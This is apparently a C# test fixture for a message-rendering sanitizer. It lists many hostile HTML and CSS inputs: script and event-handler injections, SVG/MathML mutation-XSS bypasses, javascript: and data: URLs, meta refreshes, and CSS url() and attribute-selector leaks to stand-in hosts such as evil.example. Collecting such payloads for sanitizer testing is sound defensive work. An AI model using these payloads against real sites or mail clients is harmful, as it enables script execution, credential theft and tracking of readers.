namespace Cowlook.Rendering.Tests;

/// <summary>
/// Attacks on the rendering pipeline, written for these tests from the HTML and CSS specifications and from published classes
/// of bypasses. Each one is a whole message body.
/// </summary>
internal static class HostileMarkup
{
    public static readonly string[] Scripts =
    [
        "<script>alert(1)</script>",
        "<SCRIPT SRC=//evil.example/x.js></SCRIPT>",
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
        "<script\n>alert(1)</script\t>",
        "<script/x>alert(1)</script/y>",
        "<script>alert(1)",
        "<script><!--<script></script>--><img src=x onerror=alert(1)></script>",
        "<style><script>alert(1)</script></style>",
        "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
        "<noscript><style></noscript><img src=x onerror=alert(1)></style>",
        "<template><script>alert(1)</script><img src=x onerror=alert(1)></template>",
        "<div><template shadowrootmode=open><script>alert(1)</script></template></div>",
        "<xmp><p title=\"</xmp><img src=x onerror=alert(1)>\"></xmp>",
        "<plaintext><img src=x onerror=alert(1)>",
        "<listing>&lt;img src=x onerror=alert(1)&gt;</listing>",
        "<iframe srcdoc=\"&lt;script&gt;alert(1)&lt;/script&gt;\"></iframe>",
        "<iframe src=\"javascript:alert(1)\"></iframe><iframe><img src=x onerror=alert(1)></iframe>",
        "<object data=\"data:text/html,<script>alert(1)</script>\"><embed src=//evil.example/x.swf></object>",
        "<applet code=X archive=//evil.example/a.jar><param name=a value=b></applet>",
        "<noembed><img src=\"</noembed><img src=x onerror=alert(1)>\"></noembed>",
        "<noframes><p title=\"</noframes><img src=x onerror=alert(1)>\"></noframes>",
        "<frameset onload=alert(1)><frame src=//evil.example/></frameset>",
        "<isindex action=javascript:alert(1) type=image>",
        "<marquee onstart=alert(1)>x</marquee><bgsound src=javascript:alert(1)><layer src=//evil.example>",
        "<video><source onerror=alert(1)></video><audio src=x onerror=alert(1)><track src=x>",
        "<details open ontoggle=alert(1)><summary>x</summary></details>",
        "<x-custom onfocus=alert(1) tabindex=1 autofocus>x</x-custom>",
        "<image src=x onerror=alert(1)>",
        "<dialog open onclose=alert(1)>x</dialog><slot onslotchange=alert(1)></slot><portal src=//evil.example></portal>"
    ];

    public static readonly string[] Attributes =
    [
        "<img src=x onerror=alert(1)>",
        "<img src=x\u000Bonerror=alert(1)>",
        "<img/src=x/onerror=alert(1)>",
        "<img src=\"x\"onerror=\"alert(1)\">",
        "<img src='x' ONERROR=alert(1) OnLoad=alert(2)>",
        "<p onclick=alert(1) onmouseover=alert(2) on=1 onx=2>x</p>",
        "<body onload=alert(1) onpageshow=alert(2) background=javascript:alert(3)>x",
        "<html onclick=alert(1) manifest=//evil.example/m><body>x",
        "<p \"onclick=alert(1)\">x</p><p '=x onclick=alert(1)>y</p>",
        "<a href=x\" onclick=\"alert(1)>x</a>",
        "<p title=\"&quot; onclick=&quot;alert(1)\">x</p>",
        "<p title='\" onclick=\"alert(1)'>x</p>",
        "<p title=`onclick=alert(1)`>x</p>",
        "<p title=\"&{alert(1)}\">x</p>",
        "<p style=x onclick&#61;alert(1)>x</p>",
        "<div contenteditable onbeforeinput=alert(1) data-cl-r=1 data-cl-theme=dark data-cl=reset>x</div>",
        "<p xmlns=\"javascript:x\" xlink:href=\"javascript:alert(1)\" xml:base=\"javascript:alert(1)/\">x</p>",
        "<p id=cookie name=body class=\"cl-app data-cl\" is=x-y nonce=1 slot=x part=y popover>x</p>",
        "<img name=implementation id=getElementById><a id=defaultView name=location href=x>x</a>",
        "<img srcset=\"x 1x, javascript:alert(1) 2x\" sizes=1px src=x loading=eager referrerpolicy=unsafe-url crossorigin>",
        "<a ping=//evil.example/p href=http://ok.example download=x.exe target=_top rel=opener>x</a>",
        "<p aria-label=x role=button tabindex=0 accesskey=x>x</p>"
    ];

    public static readonly string[] ForeignContent =
    [
        "<svg onload=alert(1)>",
        "<svg><script>alert(1)</script></svg>",
        "<svg><script href=data:,alert(1) /></svg>",
        "<svg><a xlink:href=javascript:alert(1)><text x=0 y=20>x</text></a></svg>",
        "<svg><animate xlink:href=#x attributeName=href values=javascript:alert(1) /><a id=x><text y=20>x</text></a></svg>",
        "<svg><use href=\"data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>#x\"/></svg>",
        "<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>",
        "<svg></p><style><a id=\"</style><img src=1 onerror=alert(1)>\">",
        "<svg><style><img src=x onerror=alert(1)></style></svg>",
        "<svg><style>&lt;img src=x onerror=alert(1)&gt;</style></svg>",
        "<svg><title><style><img title=\"</style><img src=x onerror=alert(1)>\"></title></svg>",
        "<svg><desc><noscript></desc><img src=x onerror=alert(1)></noscript></svg>",
        "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=alert(1)&gt;\">",
        "<math><mtext><table><mglyph><style><math><img src onerror=alert(1)></style></mglyph></table></mtext></math>",
        "<math><mi//xlink:href=\"data:x,<script>alert(1)</script>\">",
        "<math href=\"javascript:alert(1)\">x</math><math><maction actiontype=statusline xlink:href=javascript:alert(1)>x</maction></math>",
        "<math><annotation-xml encoding=\"text/html\"><style><img src=x onerror=alert(1)></style></annotation-xml></math>",
        "<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>",
        "<math><mtext><option><FAKEFAKE><option></option><mglyph><svg><mtext><textarea><a title=\"</textarea><img src onerror=alert(1)>\">",
        "<svg><![CDATA[><img src=x onerror=alert(1)>]]></svg>",
        "<svg><p><style><!--</style><a title=\"--><img src=x onerror=alert(1)>\"></svg>",
        "<svg/><p title=x>after"
    ];

    public static readonly string[] Mutations =
    [
        "<p><button><p>nested</p></button><form><p>x<form>y</form></form></p>",
        "<a href=http://a.example><marquee><a href=http://b.example>x</a></marquee></a>",
        "<a href=http://a.example><object><a href=http://b.example>x</a></object></a>",
        "<table><form><tr><td><form><input></table><button><table><td><button>x",
        "<table><a href=http://a.example><tr><td><a href=http://b.example>x</table></a></a>",
        "<table><tr><td><style></td></tr></table><img src=x onerror=alert(1)></style>",
        "<select><style></select><img src=x onerror=alert(1)></style></select>",
        "<select><template><style></select><img src=x onerror=alert(1)></style></template></select>",
        "<textarea><style></textarea><img src=x onerror=alert(1)></style>",
        "<title><style></title><img src=x onerror=alert(1)></style>",
        "<p title=\"--><img src=x onerror=alert(1)>\"><!-- -- >x<!--><img src=x onerror=alert(1)>-->",
        "<!--[if gte IE 4]><script>alert(1)</script><![endif]--><!--[if !mso]><!--><p>x</p><!--<![endif]-->",
        "<![if true]><p>x</p><![endif]><?xml version=1><?php echo 1 ?><p>y",
        "<!--!><img src=x onerror=alert(1)>--><!---!><img src=x onerror=alert(1)>",
        "<pre>\n\n\n\n\n\n\nx</pre><pre>&#10;&#10;&#13;y</pre>",
        "<p>a&#13;b&#0;c&#1;d&#x80;e&#xD800;f&#x110000;g\u0000h</p>",
        "<b><i><p><b><i><p><b></i></b></p><u></i>x</b><p>y</u><b><b><b><b><b><p>z",
        "<h1><h2><h3>x</h1><li><li><dd><dt>y<ul><p><li></ul><option><option>",
        "<table><tr><tr><td><table><caption><table><td>x</caption><col><p>y",
        "</p></br></body></html><p>x</p><body bgcolor=red><html lang=en>",
        "<nobr><nobr>x<table><nobr>y<tr><nobr>z<td><nobr>",
        "<button><p><button><p><button><p>x",
        "<ruby><rb>a<rt>b<rtc>c<rp>d</ruby><p><ruby><p>x",
        "<applet><p><applet><p>x</applet>y</applet><p><object><p><object><p>z",
        "<dl><dt><dd><address><dt><form><dd>x",
        "<p><details><p><summary><p>x<fieldset><legend><p>y",
        "<font size=1><p><font size=2><p><font size=3><p><font size=4><p><font size=5><p>x",
        "<center><nobr><p><center></nobr></p><tt><plaintext>x"
    ];

    public static readonly string[] Addresses =
    [
        "<a href=javascript:alert(1)>x</a>",
        "<a href=\"JaVaScRiPt:alert(1)\">x</a>",
        "<a href=\" \u0001javascript:alert(1)\">x</a>",
        "<a href=\"java\tscript:alert(1)\">x</a><a href=\"java\nscript:alert(1)\">x</a><a href=\"java&#x0D;script:alert(1)\">y</a>",
        "<a href=\"java&Tab;script&colon;alert(1)\">x</a><a href=\"&#106;avascript&#58;alert(1)\">x</a>",
        "<a href=\"javascript&#0000058alert(1)\">x</a><a href=\"javascript\u200B:alert(1)\">x</a>",
        "<a href=vbscript:msgbox(1)>x</a><a href=livescript:x>x</a><a href=mocha:x>x</a>",
        "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">x</a><a href=\"DATA:text/html,<script>\">y</a>",
        "<a href=blob:https://mail.example/1>x</a><a href=filesystem:http://x/y>x</a><a href=file:///etc/passwd>x</a><a href=about:blank>x</a>",
        "<a href=//evil.example/x>x</a><a href=/api/v1/messages>x</a><a href=x>x</a><a href=?q>x</a><a href=''>x</a><a href>x</a>",
        "<a href=\\\\evil.example\\share>x</a><a href=ms-word:ofe|u|x>x</a><a href=intent://x#Intent;end>x</a><a href=ftp://x.example>x</a>",
        "<a href=\"http://user:pw@evil.example/\">x</a><a href=\"https:\\\\evil.example\\@good.example\">x</a>",
        "<a href=\"http://ex\u0000ample.com\">x</a><a href=\"http://exa mple.com\">x</a><a href=\"http://\">x</a><a href=\"http:evil\">x</a>",
        "<a href=\"http://x.example/&quot; onclick=&quot;alert(1)\">x</a><a href=\"http://x.example/'><script>alert(1)</script>\">x</a>",
        "<a href=\"mailto:a@x.example?subject=&quot;&gt;<script>&#13;&#10;Bcc: b@x.example\">x</a><a href=\"tel:+1<script>\">x</a>",
        "<base href=javascript:alert(1)//><a href=x>x</a><base href=//evil.example/><a href=y>y</a>",
        "<base href=http://evil.example/ target=_top><a href=x>x</a><img src=y.png><p style='background:url(z.png)'>",
        "<img src=javascript:alert(1)><img src=\"data:image/svg+xml,<svg onload=alert(1)>\"><img src=data:text/html,x>",
        "<img src=\"data:image/png;base64,PHN2Zz4=\"><img src=\"data:image/gif;base64,iVBORw0KGgo=\"><img src=\"data:image/png,x\">",
        "<img src=//evil.example/x.png><img src=/api/v1/images/remote/x><img src=https://mail.example/sign-out><img src=file:///x>",
        "<img src=http://10.0.0.1/x.png><img src=\"http://u:p@evil.example/x.png\"><img src=cid:unknown><img src=cid:><img src=\"cid:a&quot;b\">",
        "<area href=javascript:alert(1)><map name=m><area shape=rect href=javascript:alert(1) coords=0,0,9,9></map><img usemap=//x src=x>",
        "<table background=javascript:alert(1)><td background=http://t.example/bg.png><th background='x\" onclick=\"y'>",
        "<q cite=javascript:alert(1)>x</q><blockquote cite=http://evil.example>x</blockquote><del cite=x>y</del>",
        "<link rel=stylesheet href=//evil.example/x.css><link rel=dns-prefetch href=//evil.example><link rel=preload as=image href=//e.example/x>"
    ];

    public static readonly string[] Documents =
    [
        "<meta http-equiv=refresh content='0;url=javascript:alert(1)'><p>x",
        "<meta http-equiv=refresh content='0;url=//evil.example'><meta http-equiv=set-cookie content=a=b><p>x",
        "<meta http-equiv=Content-Security-Policy content=\"default-src *; script-src * 'unsafe-inline'\"><p>x",
        "<meta charset=utf-7>+ADw-script+AD4-alert(1)+ADw-/script+AD4-",
        "<title></title><img src=x onerror=alert(1)></title><p>x",
        "<!DOCTYPE html PUBLIC \"-//W3C//DTD HTML 3.2//EN\"><p><table><tr><td>quirks</table></p>",
        "<!DOCTYPE html [<!ENTITY x \"<script>alert(1)</script>\">]><p>&x;</p>",
        "<form action=//evil.example method=post><input name=password type=password><button formaction=javascript:alert(1)>x</button><p>kept</p></form>",
        "<form id=a><input form=a><select><option onclick=x>y</select><textarea>z</textarea><output>o</output><keygen><datalist><option></form>",
        "<input type=image src=x onerror=alert(1)><input autofocus onfocus=alert(1)><button autofocus onfocus=alert(1)><b>x</b></button>",
        "<fieldset><legend>x</legend><progress value=1><meter value=1></meter></fieldset><label for=x>y</label>",
        "<canvas id=c></canvas><picture><source srcset=//evil.example/x><img src=http://t.example/a.png></picture>"
    ];

    public static readonly string[] Styles =
    [
        "<p style=\"background:url(javascript:alert(1))\">x</p><p style=\"background:url('java\\0073cript:alert(1)')\">y</p>",
        "<p style=\"width:expression(alert(1))\">x</p><p style=\"width:ex/**/pression(alert(1))\">y</p><p style=\"width:\\65xpression(alert(1))\">z</p>",
        "<p style=\"xss:e\\78 pression(alert(1));behavior:url(x.htc);-moz-binding:url(//evil.example/x.xml#x)\">x</p>",
        "<p style=\"width:\uFF45\uFF58\uFF50\uFF52\uFF45\uFF53\uFF53\uFF49\uFF4F\uFF4E(alert(1))\">x</p>",
        "<p style=\"color:red;}</style><script>alert(1)</script>\">x</p><p style=\"color:&lt;/style&gt;&lt;img src=x onerror=alert(1)&gt;\">y</p>",
        "<p style='font-family:\"}</style><img src=x onerror=alert(1)>\"'>x</p><p style=\"font-family:'\\3c/style\\3e\\3cimg src=x onerror=alert(1)\\3e'\">y</p>",
        "<style>@import url(//evil.example/x.css);@import '//evil.example/y.css';@charset 'utf-7';@namespace x url(//evil.example);p{color:red}</style><p>x",
        "<style>@font-face{font-family:x;src:url(//evil.example/f.woff)}@keyframes k{from{background:url(//evil.example/k)}}@page{margin:0}p{font-family:x}</style><p>x",
        "<style>@media screen{@import url(//evil.example/x);p{background:url(http://t.example/m.png)}}@supports(color:red){p{background:url(http://t.example/s)}}</style><p>x",
        "<style>@layer a{p{color:red}}@container(width>1px){p{color:red}}@property --x{syntax:'*';inherits:false}@scope(p){a{color:red}}</style><p>x",
        "<style>p{color:red</style><img src=x onerror=alert(1)><style>}p{color:blue}</style>",
        "<style>p{font-family:'</style><img src=x onerror=alert(1)>'}</style>",
        "<style><!--</style><img src=x onerror=alert(1)>--></style><style>--><img src=x></style>",
        "<style>p{background:\\75 rl(//evil.example/x)}p{background:u\\72l(\"http://t.example/y\")}p{background:URL( 'http://t.example/z' )}</style><p>x",
        "<style>p{background-image:image-set('//evil.example/x' 1x)}p{background-image:-webkit-image-set(url(//evil.example/x) 1x)}</style><p>x",
        "<style>p{background:var(--x,url(//evil.example/x))}:root{--x:url(//evil.example/y)}p{--cl-u-1:url(//evil.example/z)}</style><p>x",
        "<style>p{background-image:cross-fade(url(//e.example/a),url(//e.example/b));background-image:element(#x);background-image:paint(x);background-image:image('//e.example/x')}</style><p>x",
        "<style>p{background:attr(title url);background:src('//e.example/x');width:env(x);content:url(//e.example/c);cursor:url(//e.example/c),auto}</style><p>x",
        "<style>p{list-style-image:url(http://t.example/l);border-image:url(http://t.example/b) 1;mask:url(http://t.example/m);filter:url(http://t.example/f);clip-path:url(#x)}</style><p>x",
        "<style>input[value^=a]{background:url(http://t.example/a)}a:visited{background:url(http://t.example/v)}p:hover{background:url(http://t.example/h)}</style><p>x",
        "<style>[data-cl=reset]{display:block}html[data-cl-theme=dark]{color:red}[data\\2d cl-r]{color:red}.x[style*='--cl-u']{color:red}</style><p>x",
        "<style>[6data\\2d cl-r]{color:red}:nth-child(2data-cl){color:red}</style><p>x",
        "<style>p{position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:9999}div{position:STICKY}b{position:fi\\78 ed}</style><p>x",
        "<p style=\"position:fixed;inset:0\">x</p><p style=\"position: /**/fixed\">y</p><p style=\"all:initial;pointer-events:none;content:'x'\">z</p>",
        "<p style=\"color:red;color:rgb(1,2,3;background:url(http://t.example/x)\">x</p><p style=\"color:red)}]{[(\">y</p><p style=\"\\\">z</p>",
        "<p style=\"background:url(http://t.example/a b)\">x</p><p style=\"background:url(http://t.example/a'b)\">y</p><p style=\"background:url(http://t.example/)x);color:red\">z</p>",
        "<p style=\"background:url(&quot;http://t.example/&quot;);background:url(http://t.example/\\&quot;\\);color:red)\">x</p>",
        "<p style=\"font:message-box;font-family:url(//e.example/x);quotes:'\\\\' '\\'';font-family:'a\\\nb'\">x</p>",
        "<style type=text/x-less>p{color:red}</style><style media=print>p{color:red}</style><style type=''>p{background:url(//e.example/x)}</style><p>x",
        "<style title=x disabled nonce=y onload=alert(1)>p{color:red}</style><p>x",
        "<svg><style>p{background:url(//e.example/x)}</style></svg><math><style>p{background:url(//e.example/x)}</style></math><p>x",
        "<style>a{color:red}/*</style><p>x</p><style>*/p{background:url(//e.example/x)}</style>",
        "<style>\uFEFF@import '//e.example/x';\u0000p{color:r\u0000ed}</style><p style='col\u0000or:red;color\u00A0:red'>x"
    ];

    public static IEnumerable<string> All => [.. Scripts, .. Attributes, .. ForeignContent, .. Mutations, .. Addresses, .. Documents, .. Styles];
}
